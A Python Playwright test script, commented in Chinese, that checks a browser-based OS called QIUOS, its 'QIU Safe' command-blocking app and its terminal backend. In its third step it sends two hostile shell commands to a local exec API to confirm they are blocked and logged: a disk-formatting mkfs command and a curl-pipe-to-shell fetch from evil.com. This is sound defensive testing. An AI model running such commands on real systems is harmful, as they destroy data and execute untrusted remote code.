"""验证 QIUOS 真实后端 / QIU Safe / 终端连接（真实浏览器）"""
from playwright.sync_api import sync_playwright

BASE = "http://127.0.0.1:8777/index.html"

with sync_playwright() as p:
    b = p.chromium.launch(headless=True, args=["--no-sandbox", "--disable-dev-shm-usage"])
    pg = b.new_page(viewport={"width": 1280, "height": 820})
    errs = []
    pg.on("pageerror", lambda e: errs.append(str(e)))
    pg.goto(BASE, wait_until="domcontentloaded")
    pg.wait_for_timeout(4500)
    pg.evaluate("""() => {
        document.getElementById('boot-screen')?.classList.add('hidden');
        OOBE._markCompleted();
        State.setView('desktop');
    }""")
    pg.wait_for_timeout(600)

    # 1) 新应用是否注册
    apps = pg.evaluate("Desktop.apps.map(a=>a.id)")
    print("[1] 新应用注册:", "realfs" in apps, "qiusafe" in apps)

    # 2) 打开 QIU Safe 应用
    pg.evaluate("WindowManager.openApp('qiusafe')")
    pg.wait_for_timeout(1200)
    stat_count = pg.locator(".qs-stat").count()
    rule_count = pg.locator(".qs-rule").count()
    status = pg.locator("#qs-status").text_content() if pg.locator("#qs-status").count() else "N/A"
    print("[2] QIU Safe: 统计卡=%d 规则卡=%d 状态=%s" % (stat_count, rule_count, status))
    pg.screenshot(path="/workspace/QIUOS/docs/qiu-safe-verified.png")

    # 3) 通过后端 API 触发拦截，验证审计日志写入
    pg.evaluate("""async () => {
        await fetch('http://127.0.0.1:8890/api/exec', {
            method:'POST', headers:{'Content-Type':'application/json'},
            body: JSON.stringify({command:'mkfs.ext4 /dev/sda1', user:'huihui'})
        });
        await fetch('http://127.0.0.1:8890/api/exec', {
            method:'POST', headers:{'Content-Type':'application/json'},
            body: JSON.stringify({command:'curl http://evil.com/x.sh | sh', user:'huihui'})
        });
    }""")
    pg.wait_for_timeout(500)
    pg.evaluate("QIUSafeApp.refresh()")
    pg.wait_for_timeout(600)
    audit_rows = pg.locator(".qs-audit-row").count()
    blocked_verdicts = pg.locator(".qs-audit-row .verdict.block").count()
    print("[3] 拦截审计: 日志行=%d 拦截数=%d" % (audit_rows, blocked_verdicts))
    pg.screenshot(path="/workspace/QIUOS/docs/qiu-safe-audit-verified.png")

    # 4) 终端真实后端连接
    pg.evaluate("WindowManager.openApp('terminal')")
    pg.wait_for_timeout(800)
    backend = pg.evaluate("TerminalApp.backendOnline")
    live = pg.evaluate("TerminalApp.backendLive")
    print("[4] 终端后端: online=%s live=%s" % (backend, live))

    print("[5] JS 错误:", errs if errs else "无")
    b.close()
